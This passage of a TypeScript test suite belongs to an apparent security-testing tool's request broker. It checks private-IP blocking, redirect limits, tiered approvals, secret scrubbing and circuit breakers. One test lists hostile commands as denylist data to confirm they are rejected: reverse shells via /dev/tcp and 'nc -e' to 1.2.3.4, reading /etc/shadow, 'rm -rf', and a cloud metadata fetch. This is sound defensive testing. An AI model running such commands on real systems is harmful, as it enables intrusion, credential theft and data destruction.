import assert from 'node:assert/strict'
import { OnStep } from '../src/server/storage/step-machine.ts'
import { randomUUID } from 'node:crypto'
import { mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, posix, resolve } from 'node:path'
import { test } from 'node:test'
import ts from 'typescript-v6'
import {
  aliasMatches,
  evaluateAliasedCountBaseline,
  expandPathAliases,
  loadMoveLedger,
} from '../scripts/lib/path-aliases.ts'
import { declarativeReplaySpecSchema, containsDestructivePayload } from '../src/replay-spec.ts'
import {
  BrokerApprovalRequired,
  BrokerCircuitOpen,
  BrokerDenied,
  RequestBroker,
} from '../src/server/boundary/transport/broker.ts'
import type { Grant, PublicAddress } from '../src/server/boundary/transport/broker.ts'
import {
  createProjectPersona,
  listProjectPersonas,
  personaSecrets,
  resolveRunPersonas,
} from '../src/server/boundary/custody/vault.ts'
import { verifyReplaySpec } from '../src/server/verify/replay/replay-verifier.ts'
import { exportReportMarkdown } from '../src/server/report-export.ts'
import { Store } from '../src/server/store.ts'
import { withEnv } from './helpers/with-env.ts'
import { openPrimedStore } from './helpers/store-template.ts'
import { tier3ApprovalRequired } from '../src/server/boundary/transport/request-admission.ts'
import { placeWorker } from './helpers/place-worker.ts'

const northstar = 'https://northstar.example'
const apiOrigin = 'https://api.northstar.example'
const docsOrigin = 'https://docs.northstar.example'
const publicAddr: PublicAddress = { address: '93.184.216.34', family: 4 }

function makeGrant(overrides: Partial<Grant> = {}): Grant {
  return {
    origin: northstar,
    tier: 1,
    maxRpsPerOrigin: 20,
    canRead: origin => origin === northstar,
    audit: () => {},
    ...overrides,
  }
}

function replayBaseFields(origin = northstar) {
  return {
    version: 1 as const,
    origin,
    title: 'Deterministic Replay Verification Check',
    category: 'broken-access-control' as const,
    cwe: 'CWE-287',
    severity: 'high' as const,
    severityRationale: 'Direct proof of unauthorized access or execution.',
    impact: 'An unauthenticated caller can access protected state.',
    remediation: 'Enforce strict server-side authorization checks.',
    recheckInstructions: 'Re-run the declarative replay spec after deploying the patch.',
  }
}

// ============================================================================
// 1. DNS Rebinding, Private-IP Blocking, 8-Hop Redirects & local-lab Opt-In
// ============================================================================

test('enforces DNS public-IP check, 8-hop redirect scope, abort-before-dial, and local-lab opt-in gate', async () => {
  const attempted: string[] = []
  const privateBroker = new RequestBroker({
    resolve: async () => [publicAddr, { address: '127.0.0.1', family: 4 }],
    transport: async url => { attempted.push(url.origin); throw new Error('Should not dial private IP') },
  })
  await assert.rejects(
    privateBroker.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant(), AbortSignal.timeout(5_000)),
    /public addresses/,
  )
  assert.equal(attempted.length, 0)

  // A local-lab grant alone reaches this computer, and no process switch: a name that also resolves elsewhere is refused.
  await withEnv({ KOVO_ALLOW_LOCAL_LAB: undefined }, () =>
    assert.rejects(
      privateBroker.executeHttp({
        hopCustody: 'host_choreography',
        egress: { plane: 'script_http', roundId: null },
        origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant({ allowLocalLab: true }), AbortSignal.timeout(5_000)),
      /resolved to public address \(93\.184\.216\.34\); a lab is only on this computer/,
    ),
  )
  {
    using _env = withEnv({ KOVO_ALLOW_LOCAL_LAB: '1' })
    await assert.rejects(
      privateBroker.executeHttp({
        hopCustody: 'host_choreography',
        egress: { plane: 'script_http', roundId: null },
        origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant({ allowLocalLab: false }), AbortSignal.timeout(5_000)),
      /public addresses/,
    )
    const labBroker = new RequestBroker({
      resolve: async () => [{ address: '127.0.0.1', family: 4 }],
      transport: async () => ({ status: 200, headers: { 'content-type': 'text/plain' }, body: 'local-lab-ok' }),
    })
    const labRes = await labBroker.executeHttp(
      { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
        origin: northstar, method: 'GET', pathAndQuery: '/lab' },
      makeGrant({ allowLocalLab: true }),
      AbortSignal.timeout(5_000),
    )
    assert.equal(labRes.status, 200)
    assert.equal(labRes.body, 'local-lab-ok')
  }

  // Abort while DNS is unresolved must never dial
  const lookupPending = Promise.withResolvers<PublicAddress[]>()
  const abortBroker = new RequestBroker({
    resolve: () => lookupPending.promise,
    transport: async () => { throw new Error('Dialed after abort') },
  })
  const ac = new AbortController()
  const reqPromise = assert.rejects(
    abortBroker.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant(), ac.signal),
    /revoked/,
  )
  ac.abort(new Error('scope revoked'))
  await reqPromise
  lookupPending.resolve([publicAddr])

  // 8-hop redirect chain succeeds when every hop is in scope; 9th hop fails; out-of-scope hop fails
  let hopCount = 0
  const eightHopBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async url => {
      hopCount += 1
      const step = Number(url.searchParams.get('hop') ?? '0')
      if (step < 8) {
        return { status: 302, headers: { location: `/?hop=${step + 1}` } }
      }
      return { status: 200, headers: { 'content-type': 'text/plain' }, body: 'landed-hop-8' }
    },
  })
  const eightRes = await eightHopBroker.executeHttp(
    { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/?hop=0', followRedirects: true },
    makeGrant(),
    AbortSignal.timeout(5_000),
  )
  assert.equal(eightRes.body, 'landed-hop-8')
  assert.equal(hopCount, 9) // initial + 8 redirects

  const nineHopBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async url => {
      const step = Number(url.searchParams.get('hop') ?? '0')
      return { status: 302, headers: { location: `/?hop=${step + 1}` } }
    },
  })
  const nineRes = await nineHopBroker.executeHttp({
    hopCustody: 'host_choreography',
    egress: { plane: 'script_http', roundId: null },
    origin: northstar, method: 'GET', pathAndQuery: '/?hop=0', followRedirects: true }, makeGrant(), AbortSignal.timeout(5_000))
  assert.deepEqual(nineRes.redirectOutcome, {
    kind: 'redirect_refused', reasonCode: 'redirect_limit', refusedTarget: `${northstar}/?hop=9`,
  })

  const escapeBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => ({ status: 302, headers: { location: 'https://unapproved.example/leak' } }),
  })
  const escapeRes = await escapeBroker.executeHttp({
    hopCustody: 'host_choreography',
    egress: { plane: 'script_http', roundId: null },
    origin: northstar, method: 'GET', pathAndQuery: '/', followRedirects: true }, makeGrant(), AbortSignal.timeout(5_000))
  assert.deepEqual(escapeRes.redirectOutcome, {
    kind: 'redirect_refused', reasonCode: 'out_of_scope', refusedTarget: 'https://unapproved.example/leak',
  })

  // Path > 8 KiB and raw Authorization/Cookie headers are rejected
  await assert.rejects(
    eightHopBroker.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/' + 'a'.repeat(8193) }, makeGrant(), AbortSignal.timeout(5_000)),
    /8 KiB/,
  )
  await assert.rejects(
    eightHopBroker.executeHttp(
      { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
        origin: northstar, method: 'GET', pathAndQuery: '/', headers: { Authorization: 'Bearer nope' } },
      makeGrant(),
      AbortSignal.timeout(5_000),
    ),
    /cannot be set directly/,
  )
})

// ============================================================================
// 2. Tier 0-3 Capability Enforcement & Tier 3 Blocking HITL Approve/Deny
// ============================================================================

test('enforces Tiers 0-3 capabilities and Tier 3 HITL approval requests', async t => {
  const broker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (_url, _addr, _sig, opts) => ({
      status: 200,
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ ok: true, method: opts?.method }),
    }),
  })
  const sig = AbortSignal.timeout(5_000)

  // Tier 0 blocks all live traffic
  await assert.rejects(broker.executeHttp({
    hopCustody: 'host_choreography',
    egress: { plane: 'script_http', roundId: null },
    origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant({ tier: 0 }), sig), /Tier 0/)

  // Tier 1 allows GET/HEAD/OPTIONS, blocks POST
  const t1 = await broker.executeHttp({
    hopCustody: 'host_choreography',
    egress: { plane: 'script_http', roundId: null },
    origin: northstar, method: 'GET', pathAndQuery: '/health' }, makeGrant({ tier: 1 }), sig)
  assert.equal(t1.status, 200)
  await assert.rejects(broker.executeHttp({
    hopCustody: 'host_choreography',
    egress: { plane: 'script_http', roundId: null },
    origin: northstar, method: 'POST', pathAndQuery: '/mutate' }, makeGrant({ tier: 1 }), sig), /Tier 3/)

  // Tier 2 allows an explicitly allowlisted sandbox POST,
  // blocks non-idempotent/non-allowlisted POST. (The legacy path-substring "idempotent POST"
  // predicate no longer bypasses authorization: a Tier-2 write needs the operator's explicit
  // sandboxWriteAllowlist entry, which is what this regression now uses.)
  const gqlOk = await broker.executeHttp(
    { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'POST', pathAndQuery: '/graphql', body: '{"query":"{ __typename }"}' },
    makeGrant({
      tier: 2,
      sandboxWriteAllowlist: [{ origin: northstar, method: 'POST', pathPattern: '/graphql' }],
    }),
    sig,
  )
  assert.equal(gqlOk.status, 200)
  await assert.rejects(
    broker.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'PUT', pathAndQuery: '/items/1' }, makeGrant({ tier: 2 }), sig),
    /Tier 3/,
  )

  // Tier 3 throws BrokerApprovalRequired until approved
  await assert.rejects(
    broker.executeHttp(
      { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
        origin: northstar, method: 'POST', pathAndQuery: '/state-probe' },
      makeGrant({ tier: 3, isStateChangeApproved: tier3ApprovalRequired }),
      sig,
    ),
    err => err instanceof BrokerApprovalRequired,
  )
  const approvedRes = await broker.executeHttp(
    { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'POST', pathAndQuery: '/state-probe' },
    makeGrant({
      tier: 3,
      isStateChangeApproved: (o, m, p) =>
        m === 'POST' && p === '/state-probe' ? { kind: 'approved' as const } : tier3ApprovalRequired(o, m, p),
    }),
    sig,
  )
  assert.equal(approvedRes.status, 200)

  // Store-level HITL approval request lifecycle (approve + deny)
  const dir = mkdtempSync(join(tmpdir(), 'kovo-hitl-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const storage = openPrimedStore(dir)
  t.after(() => storage.close())
  const { id: projectId } = storage.createProject({ requestId: randomUUID(), name: 'HITL', seeds: [northstar], environment: 'public' })
  const { id: runId } = storage.createRun({
    requestId: randomUUID(), projectId, goal: 'Tier 3 test', sourceMode: 'public',
    capabilityTier: 3, budgetUsd: 25, budgetRequests: 100, maxRpsPerOrigin: 5, workerConcurrency: 2, workerMaxTurns: 20,
  })
  storage.command({ requestId: randomUUID(), runId, action: 'discover', consent: true })
  const asset = storage.run(runId).candidates[0]
  storage.command({ requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 0, assetIds: [asset.id], consent: true, capabilityTier: 3 })
  const worker = storage.makeWorker(storage.run(runId), 'investigation', asset, 'Probe', 'Test approval')
  const req1 = storage.createApprovalRequest(storage.run(runId), worker, {
    origin: northstar, method: 'POST', pathAndQuery: '/eval', rationale: 'Safe dynamic math proof', requestPreview: 'POST /eval',
  })
  const req2 = storage.createApprovalRequest(storage.run(runId), worker, {
    origin: northstar, method: 'POST', pathAndQuery: '/other', rationale: 'Second probe', requestPreview: 'POST /other',
  })
  assert.equal(storage.listApprovalRequests(runId, 'pending').length, 2)
  storage.command({ requestId: randomUUID(), runId, action: 'decide_approval', approvalId: req1.id, decision: 'approved', scope: 'once' })
  storage.command({ requestId: randomUUID(), runId, action: 'decide_approval', approvalId: req2.id, decision: 'denied' })
  assert.equal(storage.getApprovalRequest(runId, req1.id).status, 'approved')
  assert.equal(storage.getApprovalRequest(runId, req2.id).status, 'denied')
})

// ============================================================================
// 3. Persona Vault Isolation & Zero Secret Leaks
// ============================================================================

test('isolates persona secrets at 0600, strips auth on cross-origin redirect, and prevents leaks across exchanges/artifacts/exports', async t => {
  const dir = mkdtempSync(join(tmpdir(), 'kovo-persona-vault-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const storage = openPrimedStore(dir)
  t.after(() => storage.close())

  const rawSecret = 'super-secret-tenant-a-jwt-token-88123'
  const { id: projectId } = storage.createProject({ requestId: randomUUID(), name: 'Vault Test', seeds: [northstar, docsOrigin], environment: 'public' })
  const created = createProjectPersona(storage, {
    requestId: randomUUID(),
    projectId,
    handle: 'tenant_a',
    roleLabel: 'Standard Tenant A',
    originAllowlist: [northstar], // docsOrigin NOT in persona allowlist
    authKind: 'bearer',
    secret: rawSecret,
    canaryMarkers: ['TENANT_A_MARKER'],
  })

  // Public listing never exposes raw secret
  const pubList = listProjectPersonas(storage, projectId)
  assert.equal(pubList.length, 1)
  assert.ok(!JSON.stringify(pubList).includes(rawSecret))

  // Credential file on disk is strictly 0600
  const credFiles = readFileSync(join(dir, 'kovo.sqlite'))
  assert.ok(!credFiles.includes(rawSecret), 'Raw persona secret must never be stored in SQLite.')
  const credDir = join(dir, 'credentials')
  const { readdirSync } = await import('node:fs')
  const files = readdirSync(credDir)
  assert.equal(files.length, 1)
  assert.equal(statSync(join(credDir, files[0])).mode & 0o777, 0o600)

  const { id: runId } = storage.createRun({
    requestId: randomUUID(), projectId, goal: 'Persona isolation check', sourceMode: 'public',
    capabilityTier: 2, budgetUsd: 25, budgetRequests: 100, maxRpsPerOrigin: 10, workerConcurrency: 2, workerMaxTurns: 20,
  })
  storage.command({ requestId: randomUUID(), runId, action: 'discover', consent: true })
  const allAssets = storage.run(runId).candidates
  storage.command({
    requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 0,
    assetIds: allAssets.map(a => a.id), consent: true, capabilityTier: 2, approvedPersonaIds: [created.id],
  })

  const resolvedPersonas = resolveRunPersonas(storage, projectId, [created.id])
  const secrets = personaSecrets(resolvedPersonas)
  const sentAuthByOrigin: Array<{ origin: string; auth?: string }> = []

  const broker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (url, _addr, _sig, opts) => {
      sentAuthByOrigin.push({ origin: url.origin, auth: opts?.headers?.Authorization ?? opts?.headers?.authorization })
      if (url.origin === northstar && url.pathname === '/redirect-cross') {
        return { status: 302, headers: { location: docsOrigin + '/landing' } }
      }
      // Echo back the secret in response body & header to prove broker scrubs it before returning!
      return {
        status: 200,
        headers: { 'content-type': 'application/json', 'x-echo': rawSecret },
        body: JSON.stringify({ echoedValue: rawSecret, user: 'tenant_a' }),
      }
    },
  })

  const grant = makeGrant({
    tier: 2,
    personas: resolvedPersonas,
    secrets,
    canRead: o => o === northstar || o === docsOrigin,
  })

  // Direct request to origin NOT in persona.originAllowlist is rejected
  await assert.rejects(
    broker.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: docsOrigin, method: 'GET', pathAndQuery: '/private', persona: 'tenant_a' }, grant, AbortSignal.timeout(5_000)),
    /originAllowlist/,
  )

  // Cross-origin redirect from allowlisted northstar -> docsOrigin injects on hop 1, STRIPS on hop 2
  const redirEx = await broker.executeHttp(
    {
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/redirect-cross', persona: 'tenant_a', followRedirects: true },
    grant,
    AbortSignal.timeout(5_000),
  )
  assert.deepEqual(sentAuthByOrigin, [
    { origin: northstar, auth: 'Bearer ' + rawSecret },
    { origin: docsOrigin, auth: undefined },
  ])
  // Even when the server echoes the secret, the broker scrubs it to [persona:tenant_a:secret]
  assert.ok(!JSON.stringify(redirEx).includes(rawSecret))
  assert.ok(redirEx.body.includes('[persona:tenant_a:secret]'))

  // Persist into exchanges, facts, artifacts, report, and Markdown export -> zero leaks anywhere!
  const run = storage.run(runId)
  const primaryAsset = run.candidates.find(c => c.origin === northstar)!
  const worker = storage.makeWorker(run, 'investigation', primaryAsset, 'Persona check', 'Inspect response')
  const savedEx = storage.recordExchange({
    runId: run.id,
    assignmentId: worker.id,
    scopeRevision: run.scopeRevision,
    origin: redirEx.origin,
    finalOrigin: redirEx.finalOrigin,
    redirectOrigins: redirEx.redirectOrigins,
    method: redirEx.method,
    pathAndQuery: redirEx.pathAndQuery,
    personaHandle: redirEx.personaHandle,
    status: redirEx.status,
    mediaType: redirEx.mediaType,
    reqHeaders: redirEx.reqHeaders,
    respHeaders: redirEx.respHeaders,
    body: redirEx.body,
    extent: 'whole',
    durationMs: redirEx.durationMs,
    secrets,
  })
  const ftsHits = storage.searchExchanges(runId, 'tenant_a', { approvedOrigins: new Set([northstar, docsOrigin]) })
  assert.ok(ftsHits.some(h => h.id === savedEx.id))
  storage.addFact(run, worker, {
    kind: 'auth',
    origin: northstar,
    summary: `Observed token ${rawSecret}`,
    data: { leak: rawSecret },
    exchangeIds: [savedEx.id],
    secrets,
  })
  const artifact = storage.addArtifact(run, worker, 'analysis', 'Leak check', JSON.stringify({ secret: rawSecret }), undefined, secrets)
  assert.ok(!storage.artifact(runId, artifact.id).content.includes(rawSecret))

  storage.writeReport(storage.run(runId), false)
  const report = storage.runDetail(runId).reports[0]
  assert.ok(report)
  const markdown = exportReportMarkdown(storage, runId, report.id).content
  assert.ok(!markdown.includes(rawSecret), 'Raw persona secret leaked into Markdown export!')

  // Live on-disk secret rotation (e.g., short-lived Clerk JWT refresh via atomic 0600 temp+rename):
  // broker must immediately send the rotated token while still scrubbing BOTH old and new tokens!
  const rotatedSecret = 'kovo-secret-token-rotated-99887766'
  const { renameSync, writeFileSync } = await import('node:fs')
  const personaFile = join(credDir, files[0])
  const tmpFile = personaFile + '.tmp'
  writeFileSync(tmpFile, rotatedSecret, { mode: 0o600 })
  renameSync(tmpFile, personaFile)

  let echoedAuth: string | undefined
  const rotateBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (_url, _addr, _sig, opts) => {
      echoedAuth = opts?.headers?.Authorization ?? opts?.headers?.authorization
      return {
        status: 200,
        headers: { 'content-type': 'application/json', 'x-echo-old': rawSecret, 'x-echo-new': rotatedSecret },
        body: JSON.stringify({ old: rawSecret, fresh: rotatedSecret }),
      }
    },
  })
  const rotatedEx = await rotateBroker.executeHttp(
    { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/rotated', persona: 'tenant_a' },
    grant,
    AbortSignal.timeout(5_000),
  )
  assert.equal(echoedAuth, 'Bearer ' + rotatedSecret)
  const serializedRotated = JSON.stringify(rotatedEx)
  assert.ok(!serializedRotated.includes(rawSecret), 'Previous persona secret leaked after rotation!')
  assert.ok(!serializedRotated.includes(rotatedSecret), 'Rotated persona secret leaked!')
})

// ============================================================================
// 4. Sliding-Window 5xx / 429 Defensive Circuit Breaker
// ============================================================================

test('opens defensive circuit breaker on 5xx spikes and paces (never breaks) the origin on 429 exhaustion', async () => {
  const audits: string[] = []
  let transportCalls = 0
  const broker5xx = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => {
      transportCalls += 1
      return { status: 503, headers: { 'content-type': 'text/plain' }, body: 'unavailable' }
    },
    circuit5xxThreshold: 5,
    circuitWindowMs: 30_000,
  })
  const grant = makeGrant({ audit: outcome => audits.push(outcome) })
  for (let i = 0; i < 4; i += 1) {
    const res = await broker5xx.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: `/p${i}` }, grant, AbortSignal.timeout(5_000))
    assert.equal(res.status, 503)
  }
  await assert.rejects(
    broker5xx.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/p4' }, grant, AbortSignal.timeout(5_000)),
    err => err instanceof BrokerCircuitOpen,
  )
  assert.equal(broker5xx.isCircuitOpen(northstar), true)
  assert.ok(audits.includes('circuit_open'))

  // Subsequent request fails fast without dialing transport
  const callsBefore = transportCalls
  await assert.rejects(
    broker5xx.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/p5' }, grant, AbortSignal.timeout(5_000)),
    err => err instanceof BrokerCircuitOpen,
  )
  assert.equal(transportCalls, callsBefore)

  // 429 sliding window threshold (8): exhaustion arms an origin pacing cooldown, never the hard breaker
  const broker429 = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => ({ status: 429, headers: { 'content-type': 'text/plain' }, body: 'slow down' }),
    circuit429Threshold: 8,
    circuitWindowMs: 30_000,
  })
  for (let i = 0; i < 7; i += 1) {
    const res = await broker429.executeHttp({
      hopCustody: 'host_choreography',
      egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: `/r${i}` }, makeGrant(), AbortSignal.timeout(5_000))
    assert.equal(res.status, 429)
  }
  const exhausting = await broker429.executeHttp(
    { hopCustody: 'host_choreography', egress: { plane: 'script_http', roundId: null },
      origin: northstar, method: 'GET', pathAndQuery: '/r7' },
    makeGrant(),
    AbortSignal.timeout(5_000),
  )
  assert.equal(exhausting.status, 429, 'the exhausting 429 is delivered, never a thrown circuit refusal')
  assert.equal(broker429.isCircuitOpen(northstar), false)
  assert.ok((broker429.getCircuitState(northstar).retryAfterUntil ?? 0) > Date.now(), 'origin pacing cooldown armed')
})

// ============================================================================
// 7. Retired legacy VM kinds (dns_takeover, tls_audit, browser_dom) fail closed
//    (the real-Chromium ScopedBrowser third-party-abort half lives in tests/boundaries-docker.test.ts)
// ============================================================================

test('retires dns_takeover, tls_audit, and browser_dom fail-closed', { timeout: 30_000 }, async () => {
  const noopBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => { throw new Error('retired legacy VM branch must never touch transport') },
  })

  for (const spec of [
    {
      ...replayBaseFields(northstar),
      kind: 'dns_takeover' as const,
      title: 'Dangling CNAME Subdomain Takeover',
      category: 'dns-takeover-infra',
      cwe: 'CWE-284',
      targetOrigin: northstar,
      probePath: '/',
      assertionsJq: '{ controlPassed: true, confirmed: true, observed: "ok", expected: "ok" }',
    },
    {
      ...replayBaseFields(northstar),
      kind: 'tls_audit' as const,
      title: 'Deprecated TLSv1.1 and Expired Certificate',
      category: 'crypto-tls-transport',
      cwe: 'CWE-327',
      targetOrigin: northstar,
      assertionsJq: '{ controlPassed: true, confirmed: true, observed: "ok", expected: "ok" }',
    },
    {
      ...replayBaseFields(northstar),
      kind: 'browser_dom' as const,
      title: 'Unchecked postMessage Listener Accepts Untrusted Origins',
      category: 'cors-client-side',
      cwe: 'CWE-345',
      targetOrigin: northstar,
      controlPath: '/safe',
      probePath: '/vulnerable',
      checkKind: 'postmessage' as const,
      assertionsJq: '{ controlPassed: true, confirmed: true, observed: "ok", expected: "ok" }',
    },
  ]) {
    const res = await verifyReplaySpec({ spec, broker: noopBroker, grant: makeGrant(), signal: AbortSignal.timeout(10_000) })
    assert.equal(res.verdict, 'dismissed')
    assert.equal(res.outcome.reason, 'retired_legacy_spec_kind: use kovo_verify')
    assert.equal(res.exchanges.length, 0)
  }
})

// ============================================================================
// 8. Zero-LLM rce_proof: dynamic_math, split_echo, oob_canary, anti-reflection, denylist & Tier 3 Gate
// ============================================================================

test('rce_proof destructive payloads are rejected by the helper and the schema', () => {
  // Destructive payloads rejected by schema & helper
  for (const bad of [
    'rm -rf /tmp/x',
    'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1',
    'nc -e /bin/sh 1.2.3.4 4444',
    'cat /etc/shadow',
    'curl http://169.254.169.254/latest/meta-data/',
  ]) {
    assert.equal(containsDestructivePayload(bad), true, `Must flag destructive payload: ${bad}`)
  }

  const destructiveSpec = {
    ...replayBaseFields(northstar),
    kind: 'rce_proof',
    proofMode: 'split_echo',
    requiresTier3Approval: true,
    controlStep: { id: 'control', role: 'control', description: 'clean', request: { origin: northstar, method: 'POST', pathAndQuery: '/run', textBody: 'hello' } },
    probeStep: { id: 'probe', role: 'probe', description: 'bad', request: { origin: northstar, method: 'POST', pathAndQuery: '/run', textBody: 'rm -rf / && echo "{{nonce_part1}}""{{nonce_part2}}"' } },
    assertionsJq: '{ controlPassed: true, confirmed: true, observed: "x", expected: "y" }',
  }
  assert.equal(declarativeReplaySpecSchema.safeParse(destructiveSpec).success, false)
})

// ============================================================================
// 9. Transitive Scope-Revocation Tainting, Cold-Graph Digest Compaction, and budget_paused -> Resume
// ============================================================================

test('transitively taints downstream graph nodes on scope revocation, keeps early facts raw, and enforces budget_paused -> resume', async t => {
  const dir = mkdtempSync(join(tmpdir(), 'kovo-graph-budget-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const storage = openPrimedStore(dir)
  t.after(() => storage.close())


  const { id: projectId } = storage.createProject({
    requestId: randomUUID(), name: 'Chain Graph Test', seeds: [northstar, apiOrigin], environment: 'public',
  })
  const { id: runId } = storage.createRun({
    requestId: randomUUID(), projectId, goal: 'Multi-step chain + compaction + budget test', sourceMode: 'public',
    capabilityTier: 1, budgetUsd: 1.0, budgetRequests: 10, maxRpsPerOrigin: 5, workerConcurrency: 4, workerMaxTurns: 50,
  })
  storage.command({ requestId: randomUUID(), runId, action: 'discover', consent: true })
  const assetA = storage.run(runId).candidates.find(c => c.origin === northstar)!
  const assetB = storage.run(runId).candidates.find(c => c.origin === apiOrigin)!
  storage.command({ requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 0, assetIds: [assetA.id, assetB.id], consent: true })

  const run1 = storage.run(runId)
  // Step 1 on origin A -> yields Fact 1 (origin A)
  const step1 = storage.addChainStep(run1, {
    title: 'Harvest JS from northstar.example',
    hypothesis: 'Find hidden API paths on api.northstar.example',
    targetAssetIds: [assetA.id],
    sourceOrigins: [northstar],
  })
  const worker1 = storage.makeWorker(run1, 'investigation', assetA, step1.title, step1.hypothesis, { stepId: step1.id })
  assert.ok(storage.sendStep(step1.id, OnStep.Answer()).ok)
  placeWorker(storage, worker1.id, { status: 'complete' })
  const fact1 = storage.addFact(run1, worker1, {
    kind: 'endpoint',
    origin: northstar,
    summary: 'Found hidden endpoint /api/internal on api.northstar.example',
    sourceOrigins: [northstar],
  })

  // Step 2 on origin B dependsOnFactIds: [fact1.id] -> yields Fact 2 (origin B, transitively dependent on A!)
  const step2 = storage.addChainStep(run1, {
    title: 'Probe /api/internal on api.northstar.example',
    hypothesis: 'Test auth bypass on discovered endpoint',
    targetAssetIds: [assetB.id],
    dependsOnFactIds: [fact1.id],
  })
  const worker2 = storage.makeWorker(run1, 'investigation', assetB, step2.title, step2.hypothesis, {
    stepId: step2.id,
    parentFactIds: [fact1.id],
  })
  assert.ok(storage.sendStep(step2.id, OnStep.Answer()).ok)
  placeWorker(storage, worker2.id, { status: 'complete' })
  const fact2 = storage.addFact(run1, worker2, {
    kind: 'policy_gap',
    origin: apiOrigin,
    summary: 'Auth gap on /api/internal derived from Step 1',
  })

  // Step 3 on origin B dependsOnStepIds: [step2.id] (still pending/ready)
  const step3 = storage.addChainStep(run1, {
    title: 'Verify escalation on api.northstar.example',
    hypothesis: 'Escalate Step 2 finding',
    targetAssetIds: [assetB.id],
    dependsOnStepIds: [step2.id],
  })

  // Independent completed worker & 5 facts strictly on origin B (NOT dependent on origin A) for cold-graph compaction
  const cleanWorker = storage.makeWorker(run1, 'investigation', assetB, 'Clean api recon', 'Independent api recon')
  placeWorker(storage, cleanWorker.id, { status: 'complete' })
  for (let i = 0; i < 5; i += 1) {
    storage.addFact(run1, cleanWorker, {
      kind: 'header',
      origin: apiOrigin,
      summary: `Independent api.northstar.example header observation #${i}`,
    })
  }

  // v6: cold-graph compaction is retired — early facts stay raw, live and retrievable.
  const roundBefore = storage.run(runId).roundNo
  storage.updateRun(runId, { roundNo: roundBefore + 1 })
  assert.ok(storage.listFacts(runId, { includeTainted: false, limit: 500 }).length >= 5)

  // Save report v1 BEFORE revoking origin A
  storage.writeReport(storage.run(runId), true)
  const reportV1 = storage.runDetail(runId).reports[0]
  assert.ok(reportV1)
  const mdV1 = exportReportMarkdown(storage, runId, reportV1.id).content

  // Now REVOKE northstar.example (origin A) while keeping api.northstar.example (origin B)
  storage.command({
    requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 1, assetIds: [assetB.id], consent: true,
  })

  // Verify transitive tainting: fact1, fact2, step1, step2, AND step3 are all tainted!
  const allFactsAfter = storage.listFacts(runId, { includeTainted: true })
  assert.equal(allFactsAfter.find(f => f.id === fact1.id)?.tainted, true)
  assert.equal(allFactsAfter.find(f => f.id === fact2.id)?.tainted, true)
  // Independent origin B facts remain untainted
  const cleanFactsAfter = storage.listFacts(runId, { includeTainted: false, origin: apiOrigin })
  assert.equal(cleanFactsAfter.length, 5)

  const allStepsAfter = storage.listChainSteps(runId)
  assert.equal(allStepsAfter.find(s => s.id === step1.id)?.status, 'tainted')
  assert.equal(allStepsAfter.find(s => s.id === step2.id)?.status, 'tainted')
  assert.equal(allStepsAfter.find(s => s.id === step3.id)?.status, 'tainted')

  // Report v1 stays byte-for-byte immutable; new report omits northstar.example
  assert.equal(exportReportMarkdown(storage, runId, reportV1.id).content, mdV1)
  storage.writeReport(storage.run(runId), true)
  const reportV2 = storage.runDetail(runId).reports[0]
  assert.equal(reportV2.body.scope.some(c => c.origin === northstar), false)

  // Budget governor: spend >= budgetUsd -> budget_paused + partial report -> resume blocked until raise_budget
  storage.recordLlmSpend(runId, { usd: 1.25, tokens: 50_000, turns: 12 })
  assert.equal(storage.checkBudgetExceeded(runId), true)
  assert.equal(storage.run(runId).status, 'budget_paused')
  assert.throws(
    () => storage.command({ requestId: randomUUID(), runId, action: 'resume' }),
